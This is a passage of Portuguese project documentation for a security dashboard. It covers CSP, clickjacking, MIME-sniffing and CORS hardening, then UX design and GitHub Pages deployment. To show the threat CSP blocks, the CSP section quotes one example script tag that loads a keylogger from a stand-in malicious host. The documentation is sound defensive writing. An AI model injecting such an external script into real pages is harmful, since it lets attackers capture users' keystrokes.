- **Problema:** Sem CSP, um atacante que consiga injetar HTML pode carregar scripts externos de servidores maliciosos (ex: `<script src="https://evil.com/keylogger.js">`).
- **Solução:** Meta-tag CSP no `<head>` do HTML que restringe rigidamente quais domínios podem fornecer scripts (`cdn.jsdelivr.net` apenas), estilos (`fonts.googleapis.com`, `cdnjs.cloudflare.com`), fontes e imagens. Qualquer tentativa de carregar recursos de origens não listadas é bloqueada pelo navegador.

### 5.3. Blindagem contra Clickjacking
- **Problema:** Um atacante pode embutir o dashboard num iframe invisível dentro de um site falso, enganando o administrador para clicar em botões sem saber (ex: aprovar exclusão de dados).
- **Solução:** Header `X-Frame-Options: DENY` no PHP que proíbe qualquer site de embutir a aplicação em iframes.

### 5.4. Proteção contra MIME Sniffing
- **Problema:** Navegadores podem tentar "adivinhar" o tipo de um arquivo, permitindo que um atacante envie um arquivo malicioso disfarçado de imagem.
- **Solução:** Header `X-Content-Type-Options: nosniff` força o navegador a respeitar apenas o Content-Type declarado pelo servidor.

### 5.5. CORS Restritivo (Cross-Origin Resource Sharing)
- **Problema:** A configuração original `Access-Control-Allow-Origin: *` permitia que QUALQUER site na internet fizesse requisições à API e roubasse dados.
- **Solução:** CORS permitindo apenas a origem autorizada (`http://localhost:8000`). Em produção seria substituído pelo domínio real. Adicionalmente, `Access-Control-Allow-Methods: GET` impede que atacantes enviem payloads via POST/PUT/DELETE.

### 5.6. Prevenção de Insecure Direct Object Reference (IDOR) na SPA
- **Problema:** Um atacante poderia manipular o atributo `data-target` no HTML via DevTools para apontar para elementos sensíveis do DOM.
- **Solução:** O JavaScript verifica se o elemento alvo existe E se possui a classe `content-section` antes de ativá-lo. Isso garante que apenas seções legítimas podem ser navegadas.

---

## 6. DESIGN E EXPERIÊNCIA DO USUÁRIO (UX)

### Princípios de Design Aplicados
- **Light Mode Premium:** Fundo `#f4f7fb` com cards brancos puros e sombras em múltiplas camadas (sm, md, lg) para criar profundidade.
- **Tipografia Hierárquica:** Fonte Inter com pesos de 300 (light) a 700 (bold) para criar hierarquia visual clara.
- **Micro-interações:** Cards com `translateY(-4px)` e sombra expandida no hover, botões com elevação sutil, contadores numéricos animados via `requestAnimationFrame`.
- **Animações de Entrada:** Cascata `fadeInUp` com delays progressivos (0.1s a 0.6s) criando efeito de "carregamento sequencial".
- **Responsividade:** Media queries para breakpoints em 1024px e 768px, adaptando grid e sidebar automaticamente.

---

## 7. DEPLOY E HOSPEDAGEM

O projeto está publicamente acessível no GitHub e hospedado via GitHub Pages:
- **Repositório:** https://github.com/INGUERSON/threat-pulse-analytics
- **Hospedagem:** GitHub Pages (branch `main`)
- **Tecnologia de Deploy:** Estático (sem necessidade de servidor Node.js ou PHP para a interface visual, graças ao sistema de Mock Fallback)
